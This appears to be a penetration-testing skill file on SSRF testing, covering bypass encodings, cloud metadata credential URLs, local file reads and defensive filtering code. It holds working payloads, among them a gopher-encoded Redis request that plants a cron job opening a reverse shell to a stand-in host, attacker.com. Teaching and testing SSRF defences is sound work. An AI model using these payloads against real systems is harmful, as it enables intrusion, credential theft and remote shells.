---
name: ssrf-testing
description: "Professional techniques and methodology for SSRF (Server-Side Request Forgery) testing."
metadata:
  version: "1.0.0"
  tags: [penetration-testing, red-team]
---

# SSRF (Server-Side Request Forgery) Testing

## Overview

SSRF (Server-Side Request Forgery) is a vulnerability that leverages the server to make requests, enabling access to internal network resources, port scanning, or bypassing firewalls. This skill provides methods for detecting, exploiting, and defending against SSRF vulnerabilities.

## Vulnerability Principle

An application accepts a URL parameter and requests that URL. An attacker can control the request target, resulting in:
- Internal network resource access
- Local file reading
- Port scanning
- Firewall bypass
- Cloud service metadata access

## Testing Methods

### 1. Identify SSRF Input Points

**Common features:**
- URL preview/screenshot
- File upload (remote URL)
- Webhook callbacks
- API proxy
- Data import
- Image processing
- PDF generation

### 2. Basic Detection

**Test localhost:**
```
http://127.0.0.1
http://localhost
http://0.0.0.0
http://[::1]
```

**Test internal IP addresses:**
```
http://192.168.1.1
http://10.0.0.1
http://172.16.0.1
```

**Test file protocol:**
```
file:///etc/passwd
file:///C:/Windows/System32/drivers/etc/hosts
```

### 3. Bypass Techniques

**IP address encoding:**
```
127.0.0.1 → 2130706433 (decimal)
127.0.0.1 → 0x7f000001 (hexadecimal)
127.0.0.1 → 0177.0.0.1 (octal)
```

**DNS resolution bypass:**
```
127.0.0.1.xip.io
127.0.0.1.nip.io
localtest.me
```

**URL redirection:**
```
http://attacker.com/redirect → http://127.0.0.1
```

**Protocol confusion:**
```
http://127.0.0.1:80@evil.com
http://evil.com#@127.0.0.1
```

## Exploitation Techniques

### Internal Network Probing

**Port scanning:**
```bash
# Use Burp Intruder
http://127.0.0.1:22
http://127.0.0.1:3306
http://127.0.0.1:6379
http://127.0.0.1:8080
http://127.0.0.1:9200
```

**Identifying services:**
- Response time differences
- Error messages
- HTTP status codes
- Response content

### Cloud Service Metadata

**AWS EC2:**
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**Google Cloud:**
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/
```

**Azure:**
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01
```

**Alibaba Cloud:**
```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

### Internal Application Attacks

**Access admin panels:**
```
http://127.0.0.1:8080/admin
http://192.168.1.100/phpmyadmin
```

**Unauthenticated Redis access:**
```
http://127.0.0.1:6379
# Then send Redis commands
```

**FastCGI attack:**
```
http://127.0.0.1:9000
# Exploit the FastCGI protocol to execute commands
```

## Advanced Exploitation

### Gopher Protocol

**Send arbitrary protocol data:**
```
gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aquit%0d%0a
```

**Redis command execution:**
```
gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$57%0d%0a%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1%0a%0a%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0aquit%0d%0a
```

### Dict Protocol

**Port scanning and information gathering:**
```
dict://127.0.0.1:6379/info
dict://127.0.0.1:3306/status
```

### File Protocol

**Read local files:**
```
file:///etc/passwd
file:///C:/Windows/System32/drivers/etc/hosts
file:///proc/self/environ
```

## Tool Usage

### SSRFmap

```bash
# Basic scan
python3 ssrfmap.py -r request.txt -p url

# Port scan
python3 ssrfmap.py -r request.txt -p url -m portscan

# Cloud metadata
python3 ssrfmap.py -r request.txt -p url -m cloud
```

### Gopherus

```bash
# Generate Gopher payload
python gopherus.py --exploit redis
```

### Burp Collaborator

**Detect blind SSRF:**
```
http://burpcollaborator.net
# Observe whether DNS/HTTP requests arrive
```

## Verification and Reporting

### Verification Steps

1. Confirm that the request target can be controlled
2. Verify internal network resource access or port scanning
3. Assess the scope of impact (internal network penetration, data leakage, etc.)
4. Record a complete POC

### Reporting Key Points

- Vulnerability location and input parameter
- Accessible internal network resources or ports
- Complete exploitation steps and PoC
- Remediation recommendations (URL whitelist, disable dangerous protocols, etc.)

## Defensive Measures

### Recommended Solutions

1. **URL Whitelist**
   ```python
   ALLOWED_DOMAINS = ['example.com', 'cdn.example.com']
   parsed = urlparse(url)
   if parsed.netloc not in ALLOWED_DOMAINS:
       raise ValueError("Domain not allowed")
   ```

2. **Disable Dangerous Protocols**
   - Allow only http/https
   - Disallow file://, gopher://, dict://, etc.

3. **IP Address Filtering**
   ```python
   import ipaddress
   
   def is_internal_ip(ip):
       return ipaddress.ip_address(ip).is_private or \
              ipaddress.ip_address(ip).is_loopback
   ```

4. **Validate Using DNS Resolution**
   - Resolve the domain name to obtain the IP
   - Verify whether the IP is within the internal network range

5. **Network Isolation**
   - Restrict the server's outbound network access
   - Use a proxy server

## Notes

- Perform only in authorized testing environments
- Avoid impacting internal network systems
- Pay attention to protocol support in different environments
- Control request frequency during testing to avoid triggering defenses
